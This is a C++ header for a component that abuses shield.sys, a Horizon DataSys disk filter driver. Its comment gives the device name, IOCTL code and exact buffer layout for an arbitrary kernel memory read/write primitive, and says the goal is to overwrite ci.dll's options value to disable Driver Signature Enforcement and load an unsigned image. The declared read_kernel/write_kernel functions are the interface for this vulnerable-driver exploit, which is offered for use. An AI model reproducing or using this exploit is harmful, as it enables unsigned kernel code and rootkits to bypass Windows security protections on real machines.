#pragma once
#include <cstdint>

/* shield.sys - Horizon DataSys disk filter driver.
 *
 * It creates \Device\EAZShield with no security descriptor and answers IOCTL
 * 0x96102014 (METHOD_BUFFERED) with a bidirectional kernel memmove:
 *
 *   buf + 0x00  DWORD  0x58            (total length)
 *   buf + 0x04  DWORD  'wCMD'          (0x444D4377)
 *   buf + 0x08  DWORD  0xF0016         (sub-code)
 *   buf + 0x40  DWORD  direction       1 = read kernel -> buffer, 0 = write
 *   buf + 0x44  DWORD  length
 *   buf + 0x48  QWORD  kernel address
 *   buf + 0x50  bytes  data
 *
 * Enough to write the options dword in ci.dll while Driver Signature
 * Enforcement is still on, so the image can then load as a normal service. */
namespace shield
{
	bool load( );
	void unload( );
	bool is_running( );

	bool read_kernel( uint64_t address, void* buffer, uint32_t length );
	bool write_kernel( uint64_t address, const void* buffer, uint32_t length );

	bool write_dword( uint64_t address, uint32_t value );
	bool read_dword( uint64_t address, uint32_t* value );
}
